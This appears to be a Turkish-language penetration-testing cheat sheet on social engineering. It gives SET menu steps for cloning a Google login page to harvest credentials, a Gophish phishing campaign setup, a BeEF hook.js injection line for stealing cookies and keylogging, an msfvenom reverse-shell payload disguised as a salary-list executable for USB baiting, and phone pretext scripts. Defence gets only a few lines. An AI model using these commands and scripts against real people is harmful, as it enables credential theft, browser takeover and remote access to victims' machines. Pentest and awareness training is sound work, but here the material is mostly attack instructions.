# 🎭 Sosyal Mühendislik

> SET (Social Engineering Toolkit), phishing kampanyaları, Gophish, pretexting ve insan güvenlik açıklarının istismarı.

---

## 📖 Sosyal Mühendislik Nedir?

```text
İnsanların psikolojik zafiyetlerini istismar ederek
bilgi elde etme veya eylem yaptırma sanatı.

Teknikler:
  Phishing      → Sahte email/web ile kimlik avı
  Spear Phishing→ Hedefe özel, kişiselleştirilmiş
  Vishing       → Telefon üzerinden
  Smishing      → SMS ile
  Pretexting    → Sahte senaryo kurma
  Baiting       → USB bırakma, ücretsiz teklif
  Tailgating    → Fiziksel erişim (kapıdan girerken arkadan)
```

---

## 🔧 Social Engineering Toolkit (SET)

```bash
# SET başlat
sudo setoolkit

# Ana menü:
# 1) Social-Engineering Attacks
# 2) Penetration Testing (Fast-Track)
# 3) Third Party Modules

# Credential Harvester (Login sayfası klonlama):
# 1 → Social-Engineering Attacks
# 2 → Website Attack Vectors
# 3 → Credential Harvester Attack Method
# 2 → Site Cloner
# IP: 192.168.1.5 (kendi IP)
# URL: https://accounts.google.com

# Spear Phishing Email:
# 1 → Social-Engineering Attacks
# 1 → Spear-Phishing Attack Vectors
# 1 → Perform a Mass Email Attack
```

---

## 📧 Gophish — Phishing Kampanyası

```bash
# Kurulum
wget https://github.com/gophish/gophish/releases/download/v0.12.1/gophish-v0.12.1-linux-64bit.zip
unzip gophish-*.zip
chmod +x gophish
./gophish

# Arayüz: https://localhost:3333
# Kullanıcı: admin, Şifre: gophish

# Kampanya oluşturma adımları:
# 1. Email Templates → Sahte email şablonu oluştur
# 2. Landing Pages → Klonlanmış login sayfası
# 3. Sending Profiles → SMTP sunucu ayarları
# 4. Users & Groups → Hedef email listesi
# 5. Campaigns → Kampanya başlat

# İstatistikler:
# Gönderilen / Açılan / Tıklanan / Kimlik bilgisi girilen
```

---

## 🖥️ BeEF (Browser Exploitation Framework)

```bash
# BeEF başlat
sudo beef-xss
# Arayüz: http://127.0.0.1:3000/ui/panel
# Kullanıcı: beef / parola: beef

# XSS açığı olan sayfaya hook.js enjekte et:
<script src="http://192.168.1.5:3000/hook.js"></script>

# Kurban tarayıcı bağlandığında:
# → Tarayıcı bilgileri
# → Cookie çalma
# → Keylogger
# → Webcam erişimi
# → Phishing popup
```

---

## 📱 USB Bırakma (Baiting)

```bash
# Autorun payload (Windows)
# USB'ye zararlı dosya koy + çekici isimler
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=192.168.1.5 LPORT=4444 \
  -f exe -o "Maas_Listesi_2024.exe"

# HID Saldırısı (Rubber Ducky / BadUSB)
# USB takılınca klavye gibi davranır
# PowerShell reverse shell otomatik çalıştırır
```

---

## 📞 Vishing (Telefon Dolandırıcılığı)

```text
Pretexting senaryoları:
  "IT destek ekibinden arıyorum, şifrenizi sıfırlamamız gerekiyor"
  "Bankanızdan arıyoruz, doğrulama kodu gönderdik"
  "Güvenlik denetimi yapıyoruz, VPN bilgilerinizi güncellememiz lazım"

Savunma:
  → Callback politikası (sizi siz ararsınız)
  → Kimlik doğrulama prosedürü
  → Farkındalık eğitimi
```

---

## 🎯 Özet

```diff
+ SET web sitesi klonlayarak credential harvester kurar
+ Gophish profesyonel phishing kampanyası yönetimi sağlar
+ BeEF XSS ile tarayıcı kontrol altına alınır
+ Spear phishing kişiselleştirilmiş saldırı için LinkedIn araştırması şart
+ USB baiting merak güdüsünü istismar eder
+ Sosyal mühendislik teknik açık gerektirmez, insan zafiyetini hedefler
+ Farkındalık eğitimi en etkili savunmadır
```
